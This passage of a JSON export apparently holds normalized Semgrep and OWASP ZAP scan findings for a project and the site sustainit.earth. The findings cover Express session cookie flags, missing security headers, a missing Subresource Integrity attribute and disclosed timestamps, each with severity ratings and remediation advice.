                        "A02:2017 - Broken Authentication",
                        "A04:2021 - Insecure Design"
                    ],
                    "source-rule-url": "https://expressjs.com/en/advanced/best-practice-security.html",
                    "category": "security",
                    "technology": [
                        "express"
                    ],
                    "cwe2021-top25": true,
                    "subcategory": [
                        "vuln"
                    ],
                    "likelihood": "HIGH",
                    "impact": "LOW",
                    "confidence": "MEDIUM",
                    "references": [
                        "https://owasp.org/Top10/A04_2021-Insecure_Design"
                    ],
                    "license": "Semgrep Rules License v1.0. For more details, visit semgrep.dev/legal/rules-license",
                    "vulnerability_class": [
                        "Cryptographic Issues"
                    ],
                    "source": "https://semgrep.dev/r/javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-httponly",
                    "shortlink": "https://sg.run/ydBO"
                },
                "severity": "WARNING",
                "fingerprint": "requires login",
                "lines": "requires login",
                "validation_state": "NO_VALIDATOR",
                "engine_kind": "OSS"
            }
        },
        "group_id": "group-3-express-session-config",
        "relation_id": "rel-1",
        "chain_id": "cross-tool-chain-1",
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e0b"
        },
        "id": "a413d2d9-adde-49e0-932d-0ca8a07f3c9d",
        "scanner": "semgrep",
        "title": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-path",
        "description": "Default session middleware settings: `path` not set. It indicates the path of the cookie; use it to compare against the request path. If this and domain match, then send the cookie in the request.",
        "english_title": "Express.js Session Cookie Missing Path Attribute",
        "english_description": "The Express.js session middleware is configured without explicitly setting the `path` attribute for session cookies. The `path` attribute defines the URL path for which the cookie is valid. If not set, the browser defaults to the path of the resource that set the cookie, which might be too broad. This could lead to the cookie being sent to unintended paths within the same domain, potentially increasing its exposure and making it susceptible to various cookie-related attacks.",
        "severity": "MEDIUM",
        "rationale": "Express session cookie lacks path attribute, risking broader exposure within the domain.",
        "cwe": [
            "CWE-522: Insufficiently Protected Credentials"
        ],
        "owasp": [
            "A02:2017 - Broken Authentication",
            "A04:2021 - Insecure Design"
        ],
        "file": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
        "url": null,
        "location": {
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "instances": []
        },
        "solution": null,
        "references": [
            "https://owasp.org/Top10/A04_2021-Insecure_Design"
        ],
        "confidence": "MEDIUM",
        "likelihood": "HIGH",
        "scan_date": null,
        "stale": false,
        "impact": "LOW",
        "category": "Authentication",
        "subcategory": [
            "Session Management",
            "Cookie Security"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "check_id": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-path",
            "path": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "extra": {
                "message": "Default session middleware settings: `path` not set. It indicates the path of the cookie; use it to compare against the request path. If this and domain match, then send the cookie in the request.",
                "metadata": {
                    "cwe": [
                        "CWE-522: Insufficiently Protected Credentials"
                    ],
                    "owasp": [
                        "A02:2017 - Broken Authentication",
                        "A04:2021 - Insecure Design"
                    ],
                    "source-rule-url": "https://expressjs.com/en/advanced/best-practice-security.html",
                    "category": "security",
                    "technology": [
                        "express"
                    ],
                    "cwe2021-top25": true,
                    "subcategory": [
                        "vuln"
                    ],
                    "likelihood": "HIGH",
                    "impact": "LOW",
                    "confidence": "MEDIUM",
                    "references": [
                        "https://owasp.org/Top10/A04_2021-Insecure_Design"
                    ],
                    "license": "Semgrep Rules License v1.0. For more details, visit semgrep.dev/legal/rules-license",
                    "vulnerability_class": [
                        "Cryptographic Issues"
                    ],
                    "source": "https://semgrep.dev/r/javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-path",
                    "shortlink": "https://sg.run/b7pd"
                },
                "severity": "WARNING",
                "fingerprint": "requires login",
                "lines": "requires login",
                "validation_state": "NO_VALIDATOR",
                "engine_kind": "OSS"
            }
        },
        "group_id": "group-3-express-session-config",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e0c"
        },
        "id": "29798afd-bbd3-4dd5-964a-b6e97e8cd171",
        "scanner": "semgrep",
        "title": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-secure",
        "description": "Default session middleware settings: `secure` not set. It ensures the browser only sends the cookie over HTTPS.",
        "english_title": "Express.js Session Cookie Missing Secure Flag",
        "english_description": "The Express.js session middleware is configured without setting the `secure` flag for session cookies. When the `secure` flag is not set, the cookie can be transmitted over unencrypted HTTP connections. This makes the session cookie vulnerable to interception by attackers performing Man-in-the-Middle (MITM) attacks, allowing them to steal the session and potentially impersonate the user. This is particularly critical if the application handles sensitive user data.",
        "severity": "HIGH",
        "rationale": "Express session cookie lacks secure flag, risking interception over unencrypted HTTP.",
        "cwe": [
            "CWE-522: Insufficiently Protected Credentials"
        ],
        "owasp": [
            "A02:2017 - Broken Authentication",
            "A04:2021 - Insecure Design"
        ],
        "file": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
        "url": null,
        "location": {
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "instances": []
        },
        "solution": null,
        "references": [
            "https://owasp.org/Top10/A04_2021-Insecure_Design"
        ],
        "confidence": "MEDIUM",
        "likelihood": "HIGH",
        "scan_date": null,
        "stale": false,
        "impact": "HIGH",
        "category": "Authentication",
        "subcategory": [
            "Session Management",
            "Data in Transit Encryption",
            "Cookie Security"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "check_id": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-secure",
            "path": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "extra": {
                "message": "Default session middleware settings: `secure` not set. It ensures the browser only sends the cookie over HTTPS.",
                "metadata": {
                    "cwe": [
                        "CWE-522: Insufficiently Protected Credentials"
                    ],
                    "owasp": [
                        "A02:2017 - Broken Authentication",
                        "A04:2021 - Insecure Design"
                    ],
                    "source-rule-url": "https://expressjs.com/en/advanced/best-practice-security.html",
                    "category": "security",
                    "technology": [
                        "express"
                    ],
                    "cwe2021-top25": true,
                    "subcategory": [
                        "vuln"
                    ],
                    "likelihood": "HIGH",
                    "impact": "LOW",
                    "confidence": "MEDIUM",
                    "references": [
                        "https://owasp.org/Top10/A04_2021-Insecure_Design"
                    ],
                    "license": "Semgrep Rules License v1.0. For more details, visit semgrep.dev/legal/rules-license",
                    "vulnerability_class": [
                        "Cryptographic Issues"
                    ],
                    "source": "https://semgrep.dev/r/javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-secure",
                    "shortlink": "https://sg.run/9oKz"
                },
                "severity": "WARNING",
                "fingerprint": "requires login",
                "lines": "requires login",
                "validation_state": "NO_VALIDATOR",
                "engine_kind": "OSS"
            }
        },
        "group_id": "group-3-express-session-config",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e0d"
        },
        "id": "794866a0-3355-4923-b250-d689127dca26",
        "scanner": "zap",
        "title": "Missing Anti-clickjacking Header",
        "description": "<p>The response does not protect against 'ClickJacking' attacks. It should include either Content-Security-Policy with 'frame-ancestors' directive or X-Frame-Options.</p>",
        "english_title": "Missing Anti-Clickjacking HTTP Headers",
        "english_description": "The web application's responses do not include HTTP headers to protect against Clickjacking attacks. Specifically, neither the `Content-Security-Policy` with the `frame-ancestors` directive nor the `X-Frame-Options` header is present. This vulnerability allows an attacker to embed the vulnerable web page within an iframe on a malicious site, potentially tricking users into clicking on hidden elements or performing unintended actions.",
        "severity": "MEDIUM",
        "rationale": "Application lacks anti-clickjacking headers, enabling attackers to frame the site maliciously.",
        "cwe": [
            "1021"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "x-frame-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "x-frame-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "x-frame-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                }
            ]
        },
        "solution": "<p>Modern Web browsers support the Content-Security-Policy and X-Frame-Options HTTP headers. Ensure one of them is set on all web pages returned by your site/app.</p><p>If you expect the page to be framed only by pages on your server (e.g. it's part of a FRAMESET) then you'll want to use SAMEORIGIN, otherwise if you never expect the page to be framed, you should use DENY. Alternatively consider implementing Content Security Policy's \"frame-ancestors\" directive.</p>",
        "references": [
            "<p>https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Frame-Options</p>"
        ],
        "confidence": "MEDIUM",
        "likelihood": "MEDIUM",
        "scan_date": null,
        "stale": false,
        "impact": "MEDIUM",
        "category": "Security Misconfiguration",
        "subcategory": [
            "Clickjacking",
            "UI Redressing",
            "Header Misconfiguration"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10020",
            "alertRef": "10020-1",
            "alert": "Missing Anti-clickjacking Header",
            "name": "Missing Anti-clickjacking Header",
            "riskcode": "2",
            "confidence": "2",
            "riskdesc": "Medium (Medium)",
            "desc": "<p>The response does not protect against 'ClickJacking' attacks. It should include either Content-Security-Policy with 'frame-ancestors' directive or X-Frame-Options.</p>",
            "instances": [
                {
                    "id": "0",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "x-frame-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "40",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "x-frame-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "18",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "x-frame-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                }
            ],
            "count": "3",
            "solution": "<p>Modern Web browsers support the Content-Security-Policy and X-Frame-Options HTTP headers. Ensure one of them is set on all web pages returned by your site/app.</p><p>If you expect the page to be framed only by pages on your server (e.g. it's part of a FRAMESET) then you'll want to use SAMEORIGIN, otherwise if you never expect the page to be framed, you should use DENY. Alternatively consider implementing Content Security Policy's \"frame-ancestors\" directive.</p>",
            "otherinfo": "",
            "reference": "<p>https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Frame-Options</p>",
            "cweid": "1021",
            "wascid": "15",
            "sourceid": "1"
        },
        "group_id": "group-1-http-security-headers",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        },
        "instances": [
            {
                "id": "0",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "x-frame-options",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "40",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "x-frame-options",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "18",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "x-frame-options",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e0e"
        },
        "id": "5c9530fc-b2ce-4017-9359-9565dd79ff5a",
        "scanner": "zap",
        "title": "Sub Resource Integrity Attribute Missing",
        "description": "<p>The integrity attribute is missing on a script or link tag served by an external server. The integrity tag prevents an attacker who have gained access to this server from injecting a malicious content.</p>",
        "english_title": "Missing Subresource Integrity (SRI) Attribute",
        "english_description": "External script or link tags within the application's responses are missing the `integrity` attribute. Subresource Integrity (SRI) is a security feature that enables browsers to verify that resources fetched from third-party servers (like CDNs) have not been tampered with. Without SRI, if an attacker compromises the third-party server, they could inject malicious content into the served resources, which would then be executed by the client's browser without detection.",
        "severity": "HIGH",
        "rationale": "External resources lack SRI, risking malicious content injection from compromised third-party servers.",
        "cwe": [
            "345"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                    "otherinfo": ""
                }
            ]
        },
        "solution": "<p>Provide a valid integrity attribute to the tag.</p>",
        "references": [
            "<p>https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity</p>"
        ],
        "confidence": "HIGH",
        "likelihood": "MEDIUM",
        "scan_date": null,
        "stale": false,
        "impact": "HIGH",
        "category": "Security Misconfiguration",
        "subcategory": [
            "Supply Chain Attack",
            "Integrity Compromise",
            "Client-Side Protection"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "90003",
            "alertRef": "90003",
            "alert": "Sub Resource Integrity Attribute Missing",
            "name": "Sub Resource Integrity Attribute Missing",
            "riskcode": "2",
            "confidence": "3",
            "riskdesc": "Medium (High)",
            "desc": "<p>The integrity attribute is missing on a script or link tag served by an external server. The integrity tag prevents an attacker who have gained access to this server from injecting a malicious content.</p>",
            "instances": [
                {
                    "id": "17",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                    "otherinfo": ""
                },
                {
                    "id": "51",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                    "otherinfo": ""
                },
                {
                    "id": "39",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                    "otherinfo": ""
                }
            ],
            "count": "3",
            "solution": "<p>Provide a valid integrity attribute to the tag.</p>",
            "otherinfo": "",
            "reference": "<p>https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity</p>",
            "cweid": "345",
            "wascid": "15",
            "sourceid": "1"
        },
        "group_id": "group-4-other-issues",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        },
        "instances": [
            {
                "id": "17",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                "otherinfo": ""
            },
            {
                "id": "51",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                "otherinfo": ""
            },
            {
                "id": "39",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap\" rel=\"stylesheet\">",
                "otherinfo": ""
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e0f"
        },
        "id": "9f6ec42a-5591-4309-8be6-ece49800c3d8",
        "scanner": "zap",
        "title": "Insufficient Site Isolation Against Spectre Vulnerability",
        "description": "<p>Cross-Origin-Resource-Policy header is an opt-in header designed to counter side-channels attacks like Spectre. Resource should be specifically set as shareable amongst different origins.</p>",
        "english_title": "Missing or Insufficient Cross-Origin Resource Policy (CORP) Header",
        "english_description": "The web application's responses are missing or have insufficient `Cross-Origin-Resource-Policy` (CORP) headers. The CORP header is a critical security mechanism designed to mitigate side-channel attacks like Spectre by controlling which origins are allowed to load resources. Without proper configuration (e.g., `same-origin`), sensitive resources could potentially be loaded by malicious cross-origin contexts, making them susceptible to timing attacks that infer their content.",
        "severity": "MEDIUM",
        "rationale": "Missing or weak CORP header exposes resources to Spectre-like side-channel attacks.",
        "cwe": [
            "693"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "Cross-Origin-Resource-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/favicon.ico",
                    "method": "GET",
                    "param": "Cross-Origin-Resource-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "Cross-Origin-Resource-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "Cross-Origin-Resource-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "Cross-Origin-Embedder-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "Cross-Origin-Embedder-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "Cross-Origin-Embedder-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "Cross-Origin-Opener-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "Cross-Origin-Opener-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "Cross-Origin-Opener-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                }
            ]
        },
        "solution": "<p>Ensure that the application/web server sets the Cross-Origin-Resource-Policy header appropriately, and that it sets the Cross-Origin-Resource-Policy header to 'same-origin' for all web pages.</p><p>'same-site' is considered as less secured and should be avoided.</p><p>If resources must be shared, set the header to 'cross-origin'.</p><p>If possible, ensure that the end user uses a standards-compliant and modern web browser that supports the Cross-Origin-Resource-Policy header (https://caniuse.com/mdn-http_headers_cross-origin-resource-policy).</p>",
        "references": [
            "<p>https://developer.mozilla.org/en-US/docs/Web/HTTP/Cross-Origin_Resource_Policy</p>"
        ],
        "confidence": "MEDIUM",
        "likelihood": "LOW",
        "scan_date": null,
        "stale": false,
        "impact": "MEDIUM",
        "category": "Security Misconfiguration",
        "subcategory": [
            "Side-Channel Attack",
            "Information Disclosure",
            "Header Misconfiguration"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "90004",
            "alertRef": "90004-1",
            "alert": "Insufficient Site Isolation Against Spectre Vulnerability",
            "name": "Insufficient Site Isolation Against Spectre Vulnerability",
            "riskcode": "1",
            "confidence": "2",
            "riskdesc": "Low (Medium)",
            "desc": "<p>Cross-Origin-Resource-Policy header is an opt-in header designed to counter side-channels attacks like Spectre. Resource should be specifically set as shareable amongst different origins.</p>",
            "instances": [
                {
                    "id": "14",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "Cross-Origin-Resource-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "33",
                    "uri": "https://sustainit.earth/favicon.ico",
                    "method": "GET",
                    "param": "Cross-Origin-Resource-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "48",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "Cross-Origin-Resource-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "36",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "Cross-Origin-Resource-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "15",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "Cross-Origin-Embedder-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "49",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "Cross-Origin-Embedder-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "37",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "Cross-Origin-Embedder-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "16",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "Cross-Origin-Opener-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "50",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "Cross-Origin-Opener-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "38",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "Cross-Origin-Opener-Policy",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                }
            ],
            "count": "10",
            "solution": "<p>Ensure that the application/web server sets the Cross-Origin-Resource-Policy header appropriately, and that it sets the Cross-Origin-Resource-Policy header to 'same-origin' for all web pages.</p><p>'same-site' is considered as less secured and should be avoided.</p><p>If resources must be shared, set the header to 'cross-origin'.</p><p>If possible, ensure that the end user uses a standards-compliant and modern web browser that supports the Cross-Origin-Resource-Policy header (https://caniuse.com/mdn-http_headers_cross-origin-resource-policy).</p>",
            "otherinfo": "",
            "reference": "<p>https://developer.mozilla.org/en-US/docs/Web/HTTP/Cross-Origin_Resource_Policy</p>",
            "cweid": "693",
            "wascid": "14",
            "sourceid": "1"
        },
        "group_id": "group-1-http-security-headers",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.287Z"
        },
        "instances": [
            {
                "id": "14",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "Cross-Origin-Resource-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "33",
                "uri": "https://sustainit.earth/favicon.ico",
                "method": "GET",
                "param": "Cross-Origin-Resource-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "48",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "Cross-Origin-Resource-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "36",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "Cross-Origin-Resource-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "15",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "Cross-Origin-Embedder-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "49",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "Cross-Origin-Embedder-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "37",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "Cross-Origin-Embedder-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "16",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "Cross-Origin-Opener-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "50",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "Cross-Origin-Opener-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "38",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "Cross-Origin-Opener-Policy",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e10"
        },
        "id": "49693309-edfd-44d8-9fc6-594787a0f558",
        "scanner": "zap",
        "title": "Timestamp Disclosure - Unix",
        "description": "<p>A timestamp was disclosed by the application/web server. - Unix</p>",
        "english_title": "Unix Timestamp Disclosure in Application Resources",
        "english_description": "The application is disclosing Unix timestamps within its resources, specifically in JavaScript files. While timestamps themselves are not inherently sensitive, their exposure can provide attackers with valuable information about the application's build times, deployment schedules, or other operational details. This information could be aggregated to identify patterns, enumerate versions, or aid in more sophisticated reconnaissance efforts, potentially facilitating targeted attacks.",
        "severity": "LOW",
        "rationale": "Application discloses Unix timestamps, providing reconnaissance data to potential attackers.",
        "cwe": [
            "497"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "1831565813",
                    "otherinfo": "1831565813, which evaluates to: 2028-01-15 16:16:53."
                },
                {
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "1879048192",
                    "otherinfo": "1879048192, which evaluates to: 2029-07-18 05:49:52."
                }
            ]
        },
        "solution": "<p>Manually confirm that the timestamp data is not sensitive, and that the data cannot be aggregated to disclose exploitable patterns.</p>",
        "references": [
            "<p>https://cwe.mitre.org/data/definitions/200.html</p>"
        ],
        "confidence": "LOW",
        "likelihood": "VERY_LOW",
        "scan_date": null,
        "stale": false,
        "impact": "LOW",
        "category": "Information Disclosure",
        "subcategory": [
            "Reconnaissance",
            "System Information Leakage"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10096",
            "alertRef": "10096",
            "alert": "Timestamp Disclosure - Unix",
            "name": "Timestamp Disclosure - Unix",
            "riskcode": "1",
            "confidence": "1",
            "riskdesc": "Low (Low)",
            "desc": "<p>A timestamp was disclosed by the application/web server. - Unix</p>",
            "instances": [
                {
                    "id": "57",
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "1831565813",
                    "otherinfo": "1831565813, which evaluates to: 2028-01-15 16:16:53."
                },
                {
                    "id": "58",
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "1879048192",
                    "otherinfo": "1879048192, which evaluates to: 2029-07-18 05:49:52."
                }
            ],
            "count": "2",
            "solution": "<p>Manually confirm that the timestamp data is not sensitive, and that the data cannot be aggregated to disclose exploitable patterns.</p>",
            "otherinfo": "<p>1831565813, which evaluates to: 2028-01-15 16:16:53.</p>",
            "reference": "<p>https://cwe.mitre.org/data/definitions/200.html</p>",
            "cweid": "497",
            "wascid": "13",
            "sourceid": "13"
        },
        "group_id": "group-4-other-issues",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
